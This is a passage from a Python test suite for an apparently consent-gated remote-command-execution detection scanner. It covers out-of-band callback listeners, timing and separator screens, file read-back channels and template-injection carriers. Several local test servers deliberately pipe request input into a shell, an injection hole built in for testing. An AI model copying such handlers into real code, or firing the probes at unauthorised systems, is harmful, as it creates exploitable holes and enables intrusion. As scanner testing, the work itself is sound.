            [sys.executable, str(SCRIPT), "--acknowledge-consent",
             "--verify-url", "http://127.0.0.1:9/x?q=FUZZ", "--environments", "unix",
             "--contexts", "raw", "--categories", "basic_enum", "--methods", "oob",
             "--oob-host", "oob.example.com", "--verify-active-risk", "intrusive",
             "--listen-http-port", "0"],
            capture_output=True, text=True, timeout=300)
        self.assertIn("DNS probes cannot call back", result.stdout)

    def test_the_stranded_notice_reaches_an_operator_running_deser_alone(self):
        """`deser` never reaches the block the other OOB notices are printed in.

        It does not *require* a callback host, so it is not in
        `callback_methods` and no listener is started for it -- which is
        exactly the run this notice exists for, and exactly the run a notice
        placed with the others could not reach."""
        result = subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent",
             "--verify-url", "http://127.0.0.1:9/x?q=FUZZ", "--environments", "java",
             "--contexts", "raw", "--categories", "basic_enum", "--methods", "deser",
             "--oob-host", "10.0.0.9", "--max-payloads", "1"],
            capture_output=True, text=True, timeout=300)
        self.assertIn("cannot carry a token in an address", result.stdout)
        self.assertIn("deser", result.stdout)


class ListenerGateTestCase(unittest.TestCase):
    """A listener is needed by whoever calls back, not by whoever cannot run
    without a host.

    `needs_oob_host` was answering both questions. `deser` is where they come
    apart -- its shape oracle proves something with no listener at all, so the
    run must not stop when no host is named, but its DNS gadget does call back
    and needs one. Reading the gate off `needs_oob_host` started no listener
    for a `deser`-only run: the gadgets went to the target and nothing existed
    to receive the callback, with a delegated host configured perfectly."""

    def _run(self, *extra):
        return subprocess.run(
            [sys.executable, str(SCRIPT), "--acknowledge-consent",
             "--verify-url", "http://127.0.0.1:9/x?q=FUZZ", "--environments", "java",
             "--contexts", "raw", "--categories", "basic_enum", "--max-payloads", "1",
             "--listen-http-port", "0", *extra],
            capture_output=True, text=True, timeout=300).stdout

    def test_the_two_attributes_disagree_only_where_they_must(self):
        # Requiring a host implies using one; the reverse does not hold, and
        # `deser` is the method that makes the distinction worth having. A
        # method added later that got this backwards would start no listener
        # and report a clean negative about a channel that was never open.
        for name, cls in rcekit.DETECTION_METHODS.items():
            with self.subTest(method=name):
                if cls.needs_oob_host:
                    self.assertTrue(cls.uses_oob_host,
                                    f"{name} requires a callback host but claims not to use one")
        self.assertTrue(rcekit.DeserSink.uses_oob_host)
        self.assertFalse(rcekit.DeserSink.needs_oob_host)

    def test_deser_alone_with_a_host_gets_a_listener(self):
        """The defect: the gadget probes were built and sent either way, so
        with no listener they were requests the target answered and nothing
        could follow."""
        out = self._run("--methods", "deser", "--oob-host", "oob.example.com")
        self.assertIn("OOB listener up", out)

    def test_deser_with_no_host_starts_nothing(self):
        # The other half of why this is two attributes: no host named is not an
        # error for `deser`, it just means the shape oracle runs alone.
        out = self._run("--methods", "deser")
        self.assertNotIn("OOB listener up", out)

    def test_a_method_that_never_calls_back_starts_nothing(self):
        # The negative that keeps the gate from becoming "a host was named".
        out = self._run("--methods", "reflected", "--oob-host", "oob.example.com")
        self.assertNotIn("OOB listener up", out)

    def test_a_format_with_no_gadget_starts_no_listener(self):
        """Whether `deser` calls back is a property of the run, not the class.

        `--deser-formats php` builds no callback probe at all, so a listener
        started for it would wait on something that is never sent. The gate
        asks the configured method rather than its class for that reason."""
        out = self._run("--methods", "deser", "--deser-formats", "php",
                        "--oob-host", "oob.example.com")
        self.assertNotIn("OOB listener up", out)

    def test_a_format_that_has_a_gadget_still_starts_one(self):
        # The guard against the above silencing the gate altogether.
        out = self._run("--methods", "deser", "--deser-formats", "java",
                        "--oob-host", "oob.example.com")
        self.assertIn("OOB listener up", out)

    def test_an_address_a_method_cannot_use_starts_no_listener(self):
        """A listener bound for a method that cannot use the host receives
        nothing, and the run said so twice over in opposite directions.

        `deser` and `lookup` carry a token as a DNS label or not at all, so
        `build_probes` drops the host and sends no callback probe. Binding the
        ports anyway printed "the target will open outbound connections"
        directly beneath the notice saying those probes are not sent."""
        for method in ("deser", "lookup"):
            with self.subTest(method=method):
                out = self._run("--methods", method, "--oob-host", "10.0.0.9",
                                "--verify-active-risk", "intrusive")
                self.assertNotIn("OOB listener up", out)
                self.assertNotIn("will open outbound connections", out)
                self.assertIn("cannot carry a token in an address", out)

    def test_an_address_oob_can_use_still_starts_one(self):
        """The negative that keeps the above from over-reaching.

        `oob` has a second channel: with an address it drops the DNS shapes and
        puts the token in a URL path, so the listener is exactly what it needs.
        Refusing one here would take away the only method an address serves."""
        out = self._run("--methods", "oob", "--oob-host", "10.0.0.9",
                        "--verify-active-risk", "intrusive")
        self.assertIn("OOB listener up", out)


class TimingScreenDepthTestCase(unittest.TestCase):
    """`--probe-depth quick` trades probe *shapes* for requests. Narrowing the
    timing screen to the first separator looked like the same kind of saving and
    was not: it put back the ';'-only blind spot the screen exists to remove, so
    a sink that merely filters ';' reported negative — silently, and only for the
    operator who chose 'quick' to be gentle on a rate-limited target."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _separators(self, depth):
        """Every separator the screen tries, across all of its waves."""
        import random as _random
        method = ParametricTime(self.gen, {"time_base": 1.0, "probe_depth": depth})
        series, batch, seen = [], method.build_probes(self.rec, _random.Random(1)), set()
        while batch and not any(p.phase == "regress" for p in batch):
            seen |= {p.separator for p in batch}
            # Nothing breaks out, so the screen keeps widening until exhausted.
            series += [(p, Observation(status=200, body="", elapsed=0.1)) for p in batch]
            batch = method.next_probes(series)
        return seen

    def test_both_depths_screen_every_separator(self):
        # None is the `raw` rung, screened at both depths for the same reason
        # every separator is: leaving a whole sink shape undetectable is not the
        # kind of saving --probe-depth is for.
        expected = {"; ", "| ", "|| ", "&& ", "\n", None}
        self.assertEqual(self._separators("quick"), expected)
        self.assertEqual(self._separators("full"), expected)

    def test_the_two_depths_screen_identically(self):
        self.assertEqual(self._separators("quick"), self._separators("full"))

    def test_an_explicit_separator_list_still_narrows_it(self):
        # Cutting the request count by naming the sink's shape stays available;
        # it is just no longer a silent side effect of --probe-depth.
        import random as _random
        probes = ParametricTime(
            self.gen, {"time_base": 1.0, "separators": ["| "]}).build_probes(
            self.rec, _random.Random(1))
        self.assertEqual({p.separator for p in probes}, {"| "})


RAW_CAPTURE = (
    "POST /cgi-bin/status?view=summary&lang=en HTTP/1.1\r\n"
    "Host: target.example\r\n"
    "User-Agent: Mozilla/5.0\r\n"
    "Referer: http://target.example/\r\n"
    "X-Trace-Id: abc\r\n"
    "Accept-Language: en-GB\r\n"
    "Connection: keep-alive\r\n"
    "Cookie: sid=abc123; theme=dark\r\n"
    "Content-Type: application/json\r\n"
    "Content-Length: 52\r\n"
    "\r\n"
    '{"user": {"profile": {"name": "ali"}}, "tags": ["a", 2]}'
)


class FileReadBackTestCase(unittest.TestCase):
    """The `file` method's read-back channel does not have to be a web root.

    An LFI endpoint, a download or export handler, an attachment fetcher and a
    /tmp-backed preview are all read-back channels. Requiring a writable web
    root ruled every one of them out — on exactly the internal, no-egress
    targets this method exists for."""

    def setUp(self):
        self.gen = RCEKit()
        self.rec = make_record(environment="unix", context="raw")

    def _channel(self, config):
        return FileBased(self.gen, config)._channel()

    # -- resolving the two halves -------------------------------------------

    def test_the_explicit_pair_is_used_as_given(self):
        self.assertEqual(
            self._channel({"file_write_path": "/tmp",
                           "file_read_url": "http://t/dl?f={path}"}),
            ("/tmp", "http://t/dl?f={path}"))

    def test_the_webroot_alias_builds_the_same_shape(self):
        # Backward compatibility: a web root is just the case where the read URL
        # is the base plus the filename.
        self.assertEqual(
            self._channel({"webroot": "/var/www/html", "web_base_url": "http://t/"}),
            ("/var/www/html", "http://t/{name}"))

    def test_half_a_channel_is_not_a_channel(self):
        for config in ({"file_write_path": "/tmp"}, {"file_read_url": "http://t/{name}"},
                       {"webroot": "/var/www"}, {"web_base_url": "http://t"}, {}):
            self.assertIsNone(self._channel(config), config)
            self.assertFalse(FileBased(self.gen, config).applicable(self.rec), config)
            import random as _random
            self.assertEqual(FileBased(self.gen, config).build_probes(
                self.rec, _random.Random(1)), [], config)

    def test_the_explicit_flags_win_over_the_alias(self):
        self.assertEqual(
            self._channel({"webroot": "/var/www", "web_base_url": "http://t",
                           "file_write_path": "/tmp",
                           "file_read_url": "http://t/dl?f={path}"}),
            ("/tmp", "http://t/dl?f={path}"))

    # -- template rendering --------------------------------------------------

    def test_every_placeholder_is_substituted(self):
        render = FileBased._render_read_url
        self.assertEqual(render("http://t/{name}", "/tmp/a.txt", "a.txt"), "http://t/a.txt")
        self.assertEqual(render("http://t/dl?f={path}", "/tmp/a.txt", "a.txt"),
                         "http://t/dl?f=/tmp/a.txt")
        self.assertEqual(render("http://t/dl?f={path_enc}", "/tmp/a.txt", "a.txt"),
                         "http://t/dl?f=%2Ftmp%2Fa.txt")

    def test_other_braces_in_the_url_survive(self):
        # Only the three placeholders are substituted, so a URL that legitimately
        # contains braces is not mangled.
        self.assertEqual(
            FileBased._render_read_url("http://t/dl?q={\"a\":1}&f={name}", "/tmp/a.txt", "a.txt"),
            "http://t/dl?q={\"a\":1}&f=a.txt")

    # -- probe construction --------------------------------------------------

    def _probes(self, config, environment="unix"):
        import random as _random
        return FileBased(self.gen, config).build_probes(
            make_record(environment=environment, context="raw"), _random.Random(3))

    def test_the_written_path_and_the_read_url_agree(self):
        probes = self._probes({"file_write_path": "/tmp",
                               "file_read_url": "http://t/dl?f={path}"})
        self.assertTrue(probes)
        for probe in probes:
            path = probe.followup["path"]
            self.assertTrue(path.startswith("/tmp/"))
            self.assertEqual(probe.followup["url"], f"http://t/dl?f={path}")
            self.assertIn(path, probe.followup["cleanup"])

    def test_a_trailing_separator_on_the_write_path_is_not_doubled(self):
        probe = self._probes({"file_write_path": "/tmp/",
                              "file_read_url": "http://t/{name}"})[0]
        self.assertNotIn("//", probe.followup["path"])

    def test_windows_writes_with_a_backslash_and_cleans_up_with_del(self):
        probe = self._probes({"file_write_path": "C:\\inetpub\\",
                              "file_read_url": "http://t/{name}"}, environment="windows")[0]
        self.assertTrue(probe.followup["path"].startswith("C:\\inetpub\\"))
        self.assertNotIn("\\\\", probe.followup["path"])
        self.assertTrue(probe.followup["cleanup"].startswith("del "))

    def test_the_token_is_never_in_the_payload(self):
        # The oracle is unchanged: the token appears only if the target wrote it.
        for probe in self._probes({"file_write_path": "/tmp",
                                   "file_read_url": "http://t/{name}"}):
            self.assertIn(probe.expected, probe.payload,
                          "the write command carries the token by construction")
            self.assertNotIn(probe.expected, probe.followup["url"])

    # -- end to end ----------------------------------------------------------

    def _target(self, writedir, serve_webroot):
        import os

        def route(method, path, params, headers, body):
            if path == "/download":
                served = params.get("f", "")
                if served and os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 200, "no such export"
            if serve_webroot and path.startswith("/files/"):
                served = os.path.join(writedir, os.path.basename(path))
                if os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 404, "not found"
            pipe = sh_popen("echo LOOKUP " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out
        return route

    def test_a_download_handler_is_a_read_back_channel(self):
        # The case the method could not reach before: somewhere writable that no
        # web server serves, plus a handler that reads a path back.
        import tempfile
        writedir = shell_writable_dir()
        with local_target(self._target(writedir, serve_webroot=False)) as base:
            without = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"webroot": writedir, "web_base_url": f"{base}/files"}, timeout=15)
            with_channel = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"file_write_path": writedir,
                        "file_read_url": base + "/download?f={path_enc}"}, timeout=15)
        self.assertFalse([r for r in without if r["verdict"] == "executed"],
                         "precondition: nothing serves the write directory")
        self.assertTrue([r for r in with_channel if r["verdict"] == "executed"],
                        "a download handler must work as the read-back channel")

    def test_the_webroot_alias_still_confirms_on_a_web_root(self):
        import tempfile
        writedir = shell_writable_dir()
        with local_target(self._target(writedir, serve_webroot=True)) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"webroot": writedir, "web_base_url": f"{base}/files"}, timeout=15)
        self.assertTrue([r for r in results if r["verdict"] == "executed"])

    # -- authentication on the read-back fetch -------------------------------

    def test_same_origin_read_back_carries_the_runs_headers(self):
        # The write executes with the run's headers; the fetch used to go bare.
        # A generalised read-back channel is an application endpoint, and those
        # are usually behind a session.
        kept = self.gen._followup_headers(
            "http://t/a", "http://t/download",
            ["Authorization: Bearer x", "Cookie: sid=y", "Accept: */*"])
        self.assertEqual(kept, ["Authorization: Bearer x", "Cookie: sid=y", "Accept: */*"])

    def test_cross_origin_read_back_never_carries_credentials(self):
        # Replaying the target's session to another host would leak it.
        kept = self.gen._followup_headers(
            "http://t/a", "http://elsewhere/download",
            ["Authorization: Bearer x", "Cookie: sid=y", "Accept: */*"])
        self.assertEqual(kept, ["Accept: */*"])

    def test_body_headers_are_not_carried_on_the_get(self):
        kept = self.gen._followup_headers(
            "http://t/a", "http://t/b",
            ["Content-Type: application/json", "Content-Length: 12", "Accept: */*"])
        self.assertEqual(kept, ["Accept: */*"])

    def test_no_headers_stays_none(self):
        self.assertIsNone(self.gen._followup_headers("http://t/a", "http://t/b", None))
        self.assertIsNone(self.gen._followup_headers("http://t/a", "http://t/b", []))
        self.assertIsNone(self.gen._followup_headers(
            "http://t/a", "http://x/b", ["Authorization: only-this"]))

    def test_same_origin_compares_scheme_host_and_effective_port(self):
        same = RCEKit.same_origin
        self.assertTrue(same("https://t/a", "https://t:443/b"))
        self.assertTrue(same("http://T/a", "http://t:80/b"))
        self.assertFalse(same("http://t/a", "https://t/b"))
        self.assertFalse(same("http://t/a", "http://t:8080/b"))
        self.assertFalse(same("http://t/a", "http://other/b"))
        self.assertFalse(same("http://t/a", "http://t:notaport/b"))

    def test_an_authenticated_read_back_handler_confirms(self):
        # End to end: the write lands, the protected fetch authenticates, and the
        # token comes back. Without the headers this returned `negative` on a
        # target that had executed every probe.
        import os
        import tempfile
        writedir = shell_writable_dir()

        def route(method, path, params, headers, body):
            if path == "/download":
                if headers.get("Authorization") != "Bearer s3cr3t":
                    return 401, "unauthorized"
                served = params.get("f", "")
                if served and os.path.exists(served):
                    with open(served) as handle:
                        return 200, handle.read()
                return 200, "missing"
            pipe = sh_popen("echo LOOKUP " + params.get("host", "") + " 2>&1")
            out = pipe.read()
            pipe.close()
            return 200, out

        with local_target(route) as base:
            config = {"file_write_path": writedir,
                      "file_read_url": base + "/download?f={path_enc}"}
            authed = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                headers=["Authorization: Bearer s3cr3t"], config=config, timeout=15)
            bare = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config=config, timeout=15)

        self.assertTrue([r for r in authed if r["verdict"] == "executed"],
                        "the read-back fetch must authenticate like the write did")
        self.assertFalse([r for r in bare if r["verdict"] == "executed"],
                         "precondition: without the credential the handler refuses")

    def test_a_clean_target_stays_negative_through_the_new_channel(self):
        import tempfile
        writedir = shell_writable_dir()
        with local_target(lambda *a: (200, "<html>static</html>")) as base:
            results = self.gen.run_detection(
                [self.rec], url=f"{base}/?host=FUZZ", methods=["file"],
                config={"file_write_path": writedir,
                        "file_read_url": base + "/download?f={path_enc}"}, timeout=15)
        self.assertFalse([r for r in results if r["verdict"] == "executed"])


class EvalCarrierOperandTestCase(unittest.TestCase):
    """A carrier may need the operands, not the joined expression.

    Every carrier until now substituted `__EXPR__` -- the whole `a*b` -- which
    silently assumed the engine has an arithmetic operator. Two that do not,
    and that are measured false negatives today, compute through a filter and
    a tag instead:

        liquid    {{ 45013 | times: 45989 }}      -> 2070102857
        django    {% widthratio 45013 1 45989 %}  -> 2070102857

    Neither can be written with the joined expression at all, so an
    application that really does evaluate the template was reported negative.
    That is the same shape as `oob` on a `${jndi:...}` sink: probes that reach
    the target and cannot speak its language.
    """

    def setUp(self):
        self.rec = make_record(environment="unix", context="raw")
        self.gen = RCEKit()

    def _probes(self, carriers=None, config=None):
        import random
        gen = self.gen
        if carriers is not None:
            gen.eval_carriers = carriers
        method = rcekit.EvalExpr(gen, config or {})
        return method.build_probes(self.rec, random.Random(7))

    def _by_carrier(self, probes):
        return {p.carrier: p for p in probes if p.carrier}

    def test_the_operands_are_substituted_apart(self):
        probes = self._probes({"t": {"engines": ["t"],
                                     "template": "A=__A__ B=__B__"}})
        probe = self._by_carrier(probes)["t"]
        a, b = probe.payload.replace("A=", "").split(" B=")
        self.assertEqual(int(a) * int(b), int(probe.expected),
                         f"the operands do not multiply to the expected value: {probe.payload}")

    def test_the_joined_expression_still_works(self):
        # Backward compatibility: the three shipped carriers use it.
        probe = self._by_carrier(self._probes({
            "t": {"engines": ["t"], "template": "<<__EXPR__>>"}}))["t"]
        self.assertRegex(probe.payload, r"^<<\d+\*\d+>>$")

    def test_a_carrier_may_use_both(self):
        probe = self._by_carrier(self._probes({
            "t": {"engines": ["t"], "template": "__EXPR__|__A__|__B__"}}))["t"]
        expr, a, b = probe.payload.split("|")
        self.assertEqual(expr, f"{a}*{b}")

    def test_a_carrier_with_no_token_is_not_sent(self):
        """A constant payload cannot confirm, so sending it only costs a request.

        Its operands would not be random to the run, so the product would not be
        evidence the target computed anything -- and a probe that cannot confirm
        still counts toward the coverage a run reports."""
        probes = self._probes({"bad": {"engines": ["bad"], "template": "no tokens here"}})
        self.assertEqual(self._by_carrier(probes), {})

    def test_a_carrier_with_only_one_operand_is_not_sent_either(self):
        """One operand is no better than none.

        The target is never handed the other, so nothing it can compute is the
        product RCEKit is looking for. The corpus test catches this for the
        shipped carriers; this is the runtime guard, which is what a
        `--template-file` a user wrote goes through."""
        for template in ("{{ __A__ }}", "{{ times: __B__ }}"):
            with self.subTest(template=template):
                probes = self._probes({"half": {"engines": ["half"],
                                                "template": template}})
                self.assertEqual(self._by_carrier(probes), {},
                                 f"{template} cannot produce a product and was sent")

    def test_the_shipped_carriers_render_their_measured_form(self):
        probes = self._probes()          # the real corpus
        rendered = {name: p.payload for name, p in self._by_carrier(probes).items()}
        self.assertIn("liquid", rendered)
        self.assertIn("django", rendered)
        self.assertRegex(rendered["liquid"], r"^\{\{ \d+ \| times: \d+ \}\}$")
        self.assertRegex(rendered["django"], r"^\{% widthratio \d+ 1 \d+ %\}$")

    def test_a_filter_carrier_never_carries_the_product_itself(self):
        """The payload must not contain the answer.

        If it did, a target that merely echoed the payload would return the
        expected value and read as `executed` -- reflection forging execution,
        which is the one thing this oracle exists to prevent."""
        for name, probe in self._by_carrier(self._probes()).items():
            self.assertNotIn(probe.expected, probe.payload,
                             f"the {name} carrier hands the target its own answer")

    def test_eval_engines_still_narrows_to_a_new_carrier(self):
        probes = self._probes(config={"eval_engines": ("liquid",)})
        self.assertEqual(set(self._by_carrier(probes)), {"liquid"})


class EvalCarrierCorpusTestCase(unittest.TestCase):
    """A carrier is a measured false negative, never a precaution.

    The rule is written in `build_probes`: carriers exist "for the engines that
    do NOT return a bare product from a bare expression". A carrier shipped on
    a guess costs a request per context on every run for an engine the bare
    forms already cover, and nothing would ever say so.
    """

    @classmethod
    def setUpClass(cls):
        cls.carriers = RCEKit().eval_carriers

    def test_every_carrier_records_the_measurement_behind_it(self):
        for name, carrier in self.carriers.items():
            self.assertTrue(str(carrier.get("verified") or "").strip(),
                            f"the {name} carrier ships without a `verified` note")

    def test_a_verified_note_names_a_version(self):
        # "it worked once" is not a measurement; the engine build is the claim.
        for name, carrier in self.carriers.items():
            self.assertRegex(carrier["verified"], r"\d+\.\d+",
                             f"the {name} carrier's `verified` note names no version")

    def test_every_carrier_declares_the_engines_it_is_for(self):
        for name, carrier in self.carriers.items():
            self.assertTrue(carrier.get("engines"),
                            f"the {name} carrier names no engine")

    def test_the_survey_records_what_did_not_need_a_carrier(self):
        """The measurements that produced nothing are worth as much as the ones
        that did -- without them the next person re-runs the same survey."""
        data = json.loads((REPO_ROOT / "templates" / "payloads.json").read_text(
            encoding="utf-8"))
        self.assertIn("eval_carrier_survey", data)
        self.assertTrue(data["eval_carrier_survey"].get("bare_form_sufficient"))
        self.assertTrue(data["eval_carrier_survey"].get("out_of_reach"))


class DetectionQuestionTestCase(unittest.TestCase):
    """Two methods that answer the same question are not two findings.

    `reflected`, `eval`, `file`, `write`, `oob` and `time` all ask *did this
    target execute my input* and differ only in how hard they look. `lookup`
    and `deser` ask something else, and their answers stand whatever execution
    turned out to be.

    The driver used to decide this from a set of method names on the
    expensive side of a cost split, so `lookup` and `deser` were skipped on a
    candidate that had confirmed -- as though a lookup sink were a second name
    for the RCE rather than a separate property with its own remediation.

    Then it decided it from the tier instead, which is the same mistake one
    step in: a tier says how strong an answer a method can reach, and renaming
    one moved the method out of the execution group. `time` is what that costs
    -- it asks the execution question, cannot reach the strongest answer to it,
    and is the single most expensive method to run for a second name on a
    finding `reflected` already proved.
    """

    # The partition itself, written out. Not derived from any attribute the
    # implementation happens to use, because deriving it is what went wrong
    # twice: a test that recomputes the grouping rule agrees with the rule
    # whatever the rule became.
    EXPECTED_GROUPS = (
        ("reflected", "eval", "file", "write", "oob", "time", "boolean", "argv",
         # `syntax` asks the execution question and earns a weak answer to it,
         # which is the whole reason it is here: a point where execution is
         # already proven skips it, and one that is clean still gets it.
         "syntax"),
        ("lookup",),
        ("deser",),
        ("include",),
    )

    def test_the_methods_group_into_exactly_these_questions(self):
        grouped = {}
        for name in rcekit.DETECTION_METHODS:
            grouped.setdefault(rcekit.detection_question(name), set()).add(name)
        self.assertEqual(
            sorted(map(sorted, grouped.values())),
            sorted(map(sorted, (set(g) for g in self.EXPECTED_GROUPS))),
            f"the question partition moved: {grouped}")

    def test_time_asks_the_same_question_as_the_method_that_replaces_it(self):
        """The regression a declared question exists to prevent.

        `time` sleeps for every probe. Dropping out of `reflected`'s group
        means a candidate `reflected` has already proven still pays for the
        sleeps, and the finding gained is a second name for the first one."""
        for weaker in ("time", "boolean"):
            self.assertEqual(rcekit.detection_question(weaker),
                             rcekit.detection_question("reflected"),
                             f"{weaker} left the execution group")

    def test_a_methods_question_does_not_follow_its_tier(self):
        """The two axes are independent, and one case of each proves it.

        `time` shares a question with `reflected` and not a tier; `lookup`
        shares neither. A rework that made the question track the tier again
        would break exactly one of these two."""
        methods = rcekit.DETECTION_METHODS
        self.assertNotEqual(methods["time"].tier, methods["reflected"].tier)
        self.assertEqual(rcekit.detection_question("time"),
                         rcekit.detection_question("reflected"))
        self.assertNotEqual(rcekit.detection_question("lookup"),
                            rcekit.detection_question("reflected"))

    def test_the_sink_methods_ask_something_execution_cannot_answer(self):
        # The counterexample the split exists for.
        self.assertNotEqual(rcekit.detection_question("lookup"), "execution")
        self.assertNotEqual(rcekit.detection_question("deser"), "execution")
        self.assertEqual(rcekit.detection_question("time"), "execution")
        self.assertEqual(rcekit.detection_question("oob"), "execution")

    def test_the_cheap_set_is_read_from_the_classes(self):
        """Every hand-written list naming methods in this repository has gone
        stale, and this one had put `lookup` and `deser` where being skipped
        cost findings rather than requests."""
        self.assertEqual(
            rcekit.CHEAP_DETECTION_METHODS,
            {name for name, cls in rcekit.DETECTION_METHODS.items() if not cls.costly})
        self.assertEqual(rcekit.CHEAP_DETECTION_METHODS,
                         {"reflected", "eval", "argv", "include"})

    def test_a_costly_method_says_so_on_its_own_class(self):
        for name in ("file", "write", "time", "oob", "lookup", "deser", "boolean"):
            self.assertTrue(rcekit.DETECTION_METHODS[name].costly, name)
        for name in ("reflected", "eval"):
            self.assertFalse(rcekit.DETECTION_METHODS[name].costly, name)

    def test_a_method_whose_series_is_its_answer_is_costly(self):
        """`costly` decides which wave the enumeration driver runs first, and
        the question it is really asking is whether one probe buys an answer.

        For every method before `boolean` that was the same question as "does
        one probe cost more than one response", because each probe was also a
        unit of information. `boolean` fires ordinary requests and none of them
        means anything alone -- the answer is the partition across the series.
        Read the other way it would sit in the wave that exists to be answered
        cheaply, ahead of `reflected` and `eval` and spending the same
        per-question budget, at 27 requests before it can say a word."""
        for name, method in rcekit.DETECTION_METHODS.items():
            if not method.aggregate:
                continue
            with self.subTest(method=name):
                self.assertTrue(
                    method.costly,
                    f"{name} decides from a whole series but claims one probe is enough")


class CostLineQuestionTestCase(unittest.TestCase):
    """The cost line has to describe the run it precedes.

    `--max-payloads` is granted once per question, so counting it once while
    the run hands it out for every question advertised 44 requests for a run
    that sent 80. That line is the only thing an operator bounding a monitored
    engagement has to go on before the traffic starts, and it was wrong in the
    direction that matters -- under, not over.

    It went out in a measured run I printed and read past, which is the case
    for checking it rather than looking at it.
    """

    def _cost_line(self, methods, max_payloads):
        with local_target(lambda *a: (200, "<html>static</html>")) as base:
            request = (f"POST /x HTTP/1.1\r\nHost: {base.split('//')[1]}\r\n"
                       "Content-Type: application/x-www-form-urlencoded\r\n\r\na=1&b=2")
            # newline="" or Windows turns the CRLFs already in the string
            # into CRCRLF and the capture no longer parses.
            with tempfile.NamedTemporaryFile("w", suffix=".req", delete=False,
                                             encoding="utf-8", newline="") as handle:
                handle.write(request)
                path = handle.name
            try:
                result = subprocess.run(
                    [sys.executable, str(SCRIPT), "-r", path, "--auto-params", "form",
                     "--methods", methods, "--acknowledge-consent",
                     "--max-payloads", str(max_payloads), "--verify-timeout", "2"],
                    cwd=str(REPO_ROOT), capture_output=True, text=True, timeout=300)
            finally:
                os.unlink(path)
        line = next((l for l in result.stdout.splitlines() if "[detect] cost:" in l), "")
        self.assertTrue(line, f"no cost line in:\n{result.stdout[-2000:]}")
        sent = next((l for l in result.stdout.splitlines() if "probes:" in l), "")
        return line, sent, result.stdout

    def test_the_estimate_counts_every_question_the_run_will_ask(self):
        """Two questions cost two allowances, and the line says so."""
        one, _sent, _out = self._cost_line("reflected,time", 6)
        two, _sent2, _out2 = self._cost_line("reflected,deser", 6)
        per_one = int(re.search(r"~(\d+) probes", one).group(1))
        per_two = int(re.search(r"~(\d+) probes", two).group(1))
        self.assertGreater(
            per_two, per_one,
            "a run asking two questions is estimated as though it asked one:\n"
            f"  reflected,time  -> {one}\n  reflected,deser -> {two}")

    def test_the_line_names_how_many_questions_are_being_asked(self):
        line, _sent, _out = self._cost_line("reflected,deser", 6)
        self.assertIn("2 question(s) asked", line, line)

    def test_methods_answering_one_question_are_not_counted_twice(self):
        # `time` looks harder for the same thing `reflected` looks for, so
        # naming both must not double the estimate.
        line, _sent, _out = self._cost_line("reflected,time", 6)
        self.assertIn("1 question(s) asked", line, line)


class ConfirmDepthTestCase(unittest.TestCase):
    """A carrier that has confirmed has nothing left to say.

    One carrier is one (method, environment, context). Measured against a
    target that executes: a candidate spent 115 of its 120 probes after the
    first confirmation and printed 32 confirmations, 29 of which were
    duplicates inside one carrier. Those probes were not merely wasted -- they
    were spent instead of reaching carriers that were never examined at all.

    The stop is per carrier and never per candidate. A candidate may confirm as
    `unix` while a later `nodejs` carrier is the only thing a different target
    would have shown; stopping the candidate would take that away, and a run
    that stops looking reads exactly like a target with nothing left to find.
    """

    def setUp(self):
        self.gen = RCEKit()
        self.records = [make_record(environment="unix", context="raw"),
                        make_record(environment="nodejs", context="raw")]

    @contextlib.contextmanager
    def _target(self):
        """The same executing sink the ReflectedMath test uses: /vuln runs the
        injected string through a shell, /reflect echoes it without running
        it."""
        import http.server
        import socketserver
        import threading
        import urllib.parse as up

        class Handler(http.server.BaseHTTPRequestHandler):
            def log_message(self, *a):
                pass

            def do_GET(self):
                parsed = up.urlparse(self.path)
                cmd = up.parse_qs(parsed.query).get("cmd", [""])[0]
                self.send_response(200)
                self.end_headers()
                if parsed.path == "/vuln":
                    pipe = sh_popen("echo " + cmd + " 2>&1")
                    out = pipe.read()
                    pipe.close()
                else:
                    out = cmd
                try:
                    self.wfile.write(out.encode(errors="replace"))
                except BrokenPipeError:
                    pass

        server = socketserver.ThreadingTCPServer(("127.0.0.1", 0), Handler)
        threading.Thread(target=server.serve_forever, daemon=True).start()
        try:
            yield f"http://127.0.0.1:{server.server_address[1]}"
        finally:
            server.shutdown()
            server.server_close()

    def _run(self, path="/vuln", confirm_depth=None):
        config = {"confirm_depth": confirm_depth} if confirm_depth else {}
        with self._target() as base:
            return self.gen.run_detection(
                list(self.records), url=f"{base}{path}?cmd=FUZZ", methods=["reflected"],
                config=config, timeout=15)

    def test_a_carrier_stops_at_its_first_confirmation(self):
        results = self._run()
        import collections
        per_carrier = collections.Counter(
            (r["method"], r["environment"], r["context"]) for r in results
            if r["verdict"] == "executed")
        self.assertTrue(per_carrier, "precondition: the target must confirm")
        self.assertEqual(set(per_carrier.values()), {1},
                         f"a carrier confirmed more than once: {per_carrier}")

    def test_every_carrier_still_gets_its_own_chance(self):
        # The distinction the whole change rests on: per carrier, never per
        # candidate.
        results = self._run()
        confirmed = {r["environment"] for r in results if r["verdict"] == "executed"}
        self.assertGreater(len(confirmed), 1,
                           f"only one environment was examined: {confirmed}")

    def test_the_run_says_how_many_shapes_it_held_back(self):
        # A ladder that shrinks quietly is indistinguishable from a target with
        # nothing left to find, which is why the other three tallies exist.
        self._run()
        self.assertGreater(self.gen.settled_probes, 0)
        self.assertTrue(self.gen.settled_carriers)
        self.assertTrue(any("reflected/unix/raw" == k for k in self.gen.settled_carriers),
                        f"the carrier that stopped is not named: {self.gen.settled_carriers}")

    def test_every_maps_every_shape_the_sink_accepts(self):
        """The escape hatch, for an operator writing a proof of concept by hand.

        Without it the default would be the only behaviour, and which
        separators and quoting a sink accepts would stop being knowable."""
        stopped = self._run()
        gen_first = self.gen
        self.gen = RCEKit()
        exhaustive = self._run(confirm_depth="every")
        self.assertGreater(len(exhaustive), len(stopped))
        self.assertEqual(self.gen.settled_probes, 0)
        self.assertGreater(gen_first.settled_probes, 0)

    def test_nothing_is_held_back_on_a_target_that_never_confirms(self):
